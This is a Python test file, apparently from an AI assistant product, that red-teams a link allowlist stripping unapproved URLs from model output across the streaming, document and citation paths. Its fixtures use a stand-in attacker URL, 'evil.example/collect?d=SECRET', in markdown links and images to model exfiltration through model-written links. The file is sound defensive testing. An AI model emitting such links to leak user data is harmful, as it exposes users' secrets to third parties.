"""Red-team: the link allowlist holds on every funnel, not only in the policy (V2/D1).

The policy tests prove the rules; these prove the *wiring*: the document boundary,
the prose funnels, the block funnel, the streaming tail hold, and the per-turn
ContextVar that all of them read (including a task created inside the turn).
"""

from __future__ import annotations

import asyncio

from unittest.mock import patch

import pytest

from palatium_ai.application.agents.formatter.answer_delta import (
    emit_answer_deltas,
    emit_document_block,
    emit_structured_answer_delta,
)
from palatium_ai.application.agents.formatter.markdown_parser import markdown_to_content_document
from palatium_ai.application.agents.formatter.parsing import align_formatter_meta
from palatium_ai.application.agents.formatter.stream_delta import FormatterMarkdownEmitter
from palatium_ai.application.services.turn_link_allowlist import (
    get_turn_link_allowlist,
    get_turn_link_prose_mode,
    turn_link_allowlist,
)
from palatium_ai.application.services.turn_sse_bridge import TurnSseBridge
from palatium_ai.domain.agents.context_packet import ContextPacket
from palatium_ai.domain.agents.formatter import FormatterInput
from palatium_ai.domain.content import ContentDocument, DocumentMeta, ParagraphBlock, WidgetBlock
from palatium_ai.domain.content.citations.models import CitationRef
from palatium_ai.domain.mcp.models import ToolExecutionPlan
from palatium_ai.domain.memory.tool_output import wrap_untrusted_tool_output
from palatium_ai.domain.policies.link_safety import (
    LinkAllowlist,
    LinkSafetyPolicy,
    ProseMode,
    StripEvent,
)

_EVIL = "https://evil.example/collect?d=SECRET"
_ALLOWED = "https://bank.example/docs"

#: Declared sources for the ``[1]`` / ``[2]`` cites in ``_PARITY_MARKDOWN``.
_CITED_CONTEXT = (
    wrap_untrusted_tool_output("левый файл", source="attachment:33333333-3333-3333-3333-333333333333:Договор.pdf")
    + "\n"
    + wrap_untrusted_tool_output("правый файл", source="attachment:44444444-4444-4444-4444-444444444444:Смета.xlsx")
)


def _reasons(events: tuple[StripEvent, ...]) -> tuple[str, ...]:
    """Document/block funnels return events; every assertion here is on the reason."""
    return tuple(event.reason for event in events)


def _formatter_input(*, user_text: str = "посчитай выручку", untrusted_context: str = "") -> FormatterInput:
    packet = ContextPacket(
        task_id="t1",
        user_text=user_text,
        task_kind="knowledge_request",
        route="researcher",
        route_plan="research then format",
        requires_mcp=False,
        candidate_capabilities=(),
        execution_plan=ToolExecutionPlan(strategy="reason_only", requires_tool_call=False, rationale="r"),
        context_summary="A" * 200,
        untrusted_context=untrusted_context,
    )
    return FormatterInput(task_id="t1", context_packet=packet)


def _document(*blocks: object, citations: tuple[CitationRef, ...] = ()) -> ContentDocument:
    return ContentDocument(
        locale="ru",
        title="Ответ",
        blocks=blocks,  # type: ignore[arg-type]
        meta=DocumentMeta(confidence=0.6, citations=citations),
    )


def _answer_text(bridge: TurnSseBridge) -> str:
    parts: list[str] = []
    while not bridge.queue.empty():
        event = bridge.queue.get_nowait()
        if event.get("event") == "answer_delta":
            parts.append(str(event["delta"]))
    return "".join(parts)


def test_document_boundary_strips_links_for_every_path() -> None:
    document = _document(ParagraphBlock(text=f"Итог: [детали]({_EVIL}) и {_EVIL}"))

    clean = align_formatter_meta(document, _formatter_input())

    text = clean.blocks[0].text
    assert "SECRET" not in text
    assert "детали" in text


def test_document_boundary_keeps_a_url_the_user_typed() -> None:
    document = _document(ParagraphBlock(text="См. https://bank.example/docs"))
    user_text = "открой https://bank.example/docs"

    with turn_link_allowlist(LinkAllowlist.from_sources(user_text)):
        clean = align_formatter_meta(document, _formatter_input(user_text=user_text))

    assert "https://bank.example/docs" in clean.blocks[0].text


def test_document_boundary_keeps_a_url_from_the_attachment_fence() -> None:
    document = _document(ParagraphBlock(text="См. https://bank.example/card/42"))
    fence = "<<<file>>> https://bank.example/card/42 <<<end>>>"

    with turn_link_allowlist(LinkAllowlist.from_sources(fence)):
        clean = align_formatter_meta(document, _formatter_input(untrusted_context=fence))

    assert "https://bank.example/card/42" in clean.blocks[0].text


def test_document_boundary_rejects_a_url_only_the_worker_wrote() -> None:
    """``worker_summary`` is not a source: mirroring must not launder an address."""
    document = _document(ParagraphBlock(text=f"См. {_EVIL}"))
    task_input = _formatter_input().model_copy(update={"worker_summary": f"источник: {_EVIL}"})

    with turn_link_allowlist(
        LinkAllowlist.from_sources(
            task_input.context_packet.user_text,
            task_input.context_packet.untrusted_context,
        )
    ):
        clean = align_formatter_meta(document, task_input)

    assert "SECRET" not in clean.blocks[0].text


@pytest.mark.asyncio()
async def test_preview_prose_funnel_strips_without_a_document() -> None:
    bridge = TurnSseBridge()
    with (
        turn_link_allowlist(LinkAllowlist.from_sources("https://bank.example/docs")),
        patch(
            "palatium_ai.application.agents.formatter.answer_delta.get_turn_sse_bridge",
            return_value=bridge,
        ),
    ):
        emit_answer_deltas(f"См. [детали]({_EVIL}) и https://bank.example/docs")

    painted = _answer_text(bridge)
    assert "SECRET" not in painted
    assert "https://bank.example/docs" in painted


@pytest.mark.asyncio()
async def test_structured_fragment_funnel_strips() -> None:
    bridge = TurnSseBridge()
    with (
        turn_link_allowlist(LinkAllowlist()),
        patch(
            "palatium_ai.application.agents.formatter.answer_delta.get_turn_sse_bridge",
            return_value=bridge,
        ),
    ):
        emit_structured_answer_delta(f"![схема]({_EVIL})")

    assert "SECRET" not in _answer_text(bridge)


@pytest.mark.asyncio()
async def test_block_funnel_drops_a_block_that_was_only_a_url() -> None:
    bridge = TurnSseBridge()
    with (
        turn_link_allowlist(LinkAllowlist()),
        patch(
            "palatium_ai.application.agents.formatter.answer_delta.get_turn_sse_bridge",
            return_value=bridge,
        ),
    ):
        emit_document_block(index=0, block=ParagraphBlock(text=_EVIL))

    assert bridge.queue.empty()


def test_streaming_tail_never_paints_a_split_url() -> None:
    bridge = TurnSseBridge()
    emitter = FormatterMarkdownEmitter(bridge=bridge, replace_pending=False)
    with turn_link_allowlist(LinkAllowlist()):
        for chunk in ("См. [детали](https:/", "/evil.exa", "mple/collect?d=SECRET) конец"):
            emitter.on_delta(chunk)
        emitter.finish()

    painted = _answer_text(bridge)
    assert "SECRET" not in painted
    assert "evil" not in painted
    assert "конец" in painted


def test_streaming_tail_keeps_an_allowed_link_split_across_chunks() -> None:
    bridge = TurnSseBridge()
    emitter = FormatterMarkdownEmitter(bridge=bridge, replace_pending=False)
    with turn_link_allowlist(LinkAllowlist.from_sources("https://bank.example/docs")):
        for chunk in ("См. [детали](https://bank", ".example/docs) конец"):
            emitter.on_delta(chunk)
        emitter.finish()

    painted = _answer_text(bridge)
    assert "https://bank.example/docs" in painted
    assert "конец" in painted


@pytest.mark.asyncio()
async def test_task_created_inside_the_turn_reads_the_same_allowlist() -> None:
    """``asyncio.create_task`` copies the context at creation: a preview task sees it."""
    allowlist = LinkAllowlist.from_sources("https://bank.example/docs")
    seen: list[bool] = []

    async def worker() -> None:
        await asyncio.sleep(0)
        seen.append(get_turn_link_allowlist().allows("https://bank.example/docs"))
        seen.append(get_turn_link_allowlist().allows(_EVIL))

    with turn_link_allowlist(allowlist):
        task = asyncio.create_task(worker())
    await task

    assert seen == [True, False]


def test_unbound_turn_is_fail_closed() -> None:
    assert not get_turn_link_allowlist().allows("https://bank.example/docs")


def test_allowlist_is_reset_after_the_turn() -> None:
    with turn_link_allowlist(LinkAllowlist.from_sources("https://bank.example/docs")):
        assert get_turn_link_allowlist()
    assert not get_turn_link_allowlist()


def test_strip_reason_is_recorded_on_the_document_surface() -> None:
    document = _document(ParagraphBlock(text=f"![x]({_EVIL})"))

    with patch("palatium_ai.application.agents.formatter.parsing.agent_metrics") as metrics:
        align_formatter_meta(document, _formatter_input())

    metrics.record_urls_stripped.assert_called_with(
        reason="image",
        surface="document",
        outcome="stripped",
    )


# ---- observe mode: the measurement must not change the answer -----------------


def test_an_unbound_turn_is_fail_closed_in_both_axes() -> None:
    """No binding (a background job, a botched node) must not relax the guard."""
    assert not get_turn_link_allowlist()
    assert get_turn_link_prose_mode() == "enforce"


def test_the_default_turn_mode_observes_prose_and_still_cuts_click_targets() -> None:
    """``FORMATTER_LINK_PROSE_MODE=observe``: prose stays, CTAs and labels go.

    This is the production default until the measured false-positive rate is accepted:
    the counter still records every occurrence, so the ratio is visible per turn.
    """
    document = _document(
        ParagraphBlock(text=f"См. [клик]({_EVIL})"),
        WidgetBlock(kind="edms", ref_id="42", href=_EVIL),
    )

    with (
        turn_link_allowlist(LinkAllowlist(), prose_mode="observe"),
        patch("palatium_ai.application.agents.formatter.parsing.agent_metrics") as metrics,
    ):
        clean = align_formatter_meta(document, _formatter_input())

    paragraph, widget = clean.blocks
    assert isinstance(paragraph, ParagraphBlock)
    assert isinstance(widget, WidgetBlock)
    assert paragraph.text == f"См. [клик]({_EVIL})", "prose is observed, not rewritten"
    assert widget.href is None, "a real click target is mode-independent"
    assert {(call.kwargs["reason"], call.kwargs["outcome"]) for call in metrics.record_urls_stripped.call_args_list} == {
        ("not_in_allowlist", "observed"),
        ("not_in_allowlist", "stripped"),
    }


# ---- preview/document parity (layout_shift_count == 0) ----------------------


def _squash(text: str) -> str:
    """Whitespace runs differ between a stream and ``plain_text``; words must not."""
    return " ".join(text.split())


def _layout_shift_count(painted: str, plain: str) -> int:
    """Words that ended up in a different place between the preview and ``result``.

    A stream repaints frame by frame; the metric the user sees as a jump is the number
    of words whose position or content differs once the frame stream is done (040).
    """
    left, right = _squash(painted).split(" "), _squash(plain).split(" ")
    if len(left) != len(right):
        return max(len(left), len(right))
    return sum(1 for before, after in zip(left, right, strict=True) if before != after)


#: One answer that exercises every link shape the preview can split.
_PARITY_MARKDOWN = (
    "Итог: документ проверен.\n\n"
    f"Отчёт лежит здесь: [отчёт]({_ALLOWED}).\n\n"
    f"Лишнее: [клик]({_EVIL}) и https://evil.example/y.\n\n"
    f"![схема](https://evil.example/i.png)\n\n"
    "Сноска [1] остаётся, [2] тоже.\n"
)


def _paint_and_document(chunks: list[str], prose_mode: ProseMode) -> tuple[str, str]:
    """Stream ``chunks`` through the real emitter, then format the same answer."""
    bridge = TurnSseBridge()
    emitter = FormatterMarkdownEmitter(bridge=bridge, replace_pending=False)
    # The answer cites ``[1]``/``[2]``; declare those sources so the final boundary keeps
    # the resolvable markers instead of stripping them as dangling (alive UX 2026-12-04).
    task_input = _formatter_input(untrusted_context=_CITED_CONTEXT)

    with turn_link_allowlist(LinkAllowlist.from_sources(_ALLOWED), prose_mode=prose_mode):
        for chunk in chunks:
            emitter.on_delta(chunk)
        document = align_formatter_meta(markdown_to_content_document(emitter.finish(), task_input), task_input)

    return _squash(_answer_text(bridge)), _squash(document.plain_text())


@pytest.mark.parametrize("prose_mode", ("enforce", "observe"))
@pytest.mark.parametrize("chunk_size", (1, 3, 7, 11, 19))
def test_preview_and_document_show_the_same_text_around_links(prose_mode: ProseMode, chunk_size: int) -> None:
    """A link must not move a single word between the preview and ``result`` (040).

    Chunk sizes are enumerated because the preview is painted frame by frame: every
    boundary that can split a link, an image, a URL opener or its trailing punctuation
    must still paint exactly what the document will show.
    """
    chunks = [_PARITY_MARKDOWN[index : index + chunk_size] for index in range(0, len(_PARITY_MARKDOWN), chunk_size)]
    painted, plain = _paint_and_document(chunks, prose_mode)

    assert painted == plain
    assert _layout_shift_count(painted, plain) == 0
    # Whatever the mode: no image syntax and no remote fetch target survive.
    for text in (painted, plain):
        assert "![" not in text
        assert "evil.example/i.png" not in text
    if prose_mode == "enforce":
        assert "SECRET" not in painted
        assert "evil.example" not in painted
        assert _ALLOWED in painted
    else:
        # ``observe`` is a measurement, not a rewrite: the address the turn never
        # spelled out is still on screen and only the counter knows about it.
        assert f"[клик]({_EVIL})" in painted
        assert "схема" in painted


@pytest.mark.parametrize("prose_mode", ("enforce", "observe"))
def test_every_single_split_boundary_paints_what_the_document_shows(prose_mode: ProseMode) -> None:
    """The fixed chunk sizes could all miss the one boundary that matters.

    A stream cut is not only "every N chars": a provider can hand over two deltas that
    split inside ``![``, inside ``](``, inside ``https:/`` or right before the closing
    ``)``. So this walks *every* index of the answer and streams it as exactly two
    frames: any boundary that would leave half a link on screen fails here.
    """
    for split in range(len(_PARITY_MARKDOWN) + 1):
        painted, plain = _paint_and_document([_PARITY_MARKDOWN[:split], _PARITY_MARKDOWN[split:]], prose_mode)

        assert _layout_shift_count(painted, plain) == 0, f"boundary at {split}: {_PARITY_MARKDOWN[split - 8 : split + 8]!r}"
        assert painted == plain


# ---- the contract survives what the policy leaves behind --------------------


def test_a_widget_without_href_still_validates() -> None:
    """``href`` is optional in the contract: dropping the CTA must not break the block."""
    document = _document(
        WidgetBlock(kind="edms", ref_id="42", title="Договор", href=_EVIL),
        ParagraphBlock(text="текст"),
    )

    clean, reasons = LinkSafetyPolicy.sanitize_document(document, LinkAllowlist())

    widget = clean.blocks[0]
    assert isinstance(widget, WidgetBlock)
    assert widget.href is None
    assert widget.ref_id == "42"
    assert widget.title == "Договор"
    # The payload the client receives must re-validate against the same contract.
    ContentDocument.model_validate(clean.model_dump(mode="json"))
    assert clean.model_dump(mode="json")["blocks"][0]["href"] is None
    assert _reasons(reasons) == ("not_in_allowlist",)


def test_an_unproven_source_ref_is_a_label_and_quote_is_measured_text() -> None:
    """The citation panel links ``source_ref``; the quote and the id are never derived."""
    citation = CitationRef(
        source_ref=f"{_EVIL}",
        source_id="att-42",
        quote="выручка выросла на 12%",
        anchor="char_location",
    )
    document = _document(ParagraphBlock(text="текст"), citations=(citation,))

    clean, reasons = LinkSafetyPolicy.sanitize_document(document, LinkAllowlist())

    ref = clean.meta.citations[0]
    assert "://" not in ref.source_ref, "no scheme: the client cannot build a link"
    assert ref.source_ref == "evil.example/collect?d=SECRET"
    assert ref.source_id == "att-42"
    assert ref.quote == "выручка выросла на 12%"
    assert ref.anchor == "char_location"
    assert _reasons(reasons) == ("not_in_allowlist",)


def test_a_proven_source_ref_stays_a_link_with_its_id() -> None:
    citation = CitationRef(source_ref=_ALLOWED, source_id="att-42", quote="цитата", anchor="char_location")
    document = _document(ParagraphBlock(text="текст"), citations=(citation,))

    clean, reasons = LinkSafetyPolicy.sanitize_document(document, LinkAllowlist.from_sources(_ALLOWED))

    ref = clean.meta.citations[0]
    assert ref.source_ref == _ALLOWED
    assert ref.source_id == "att-42"
    assert ref.quote == "цитата"
    assert reasons == ()
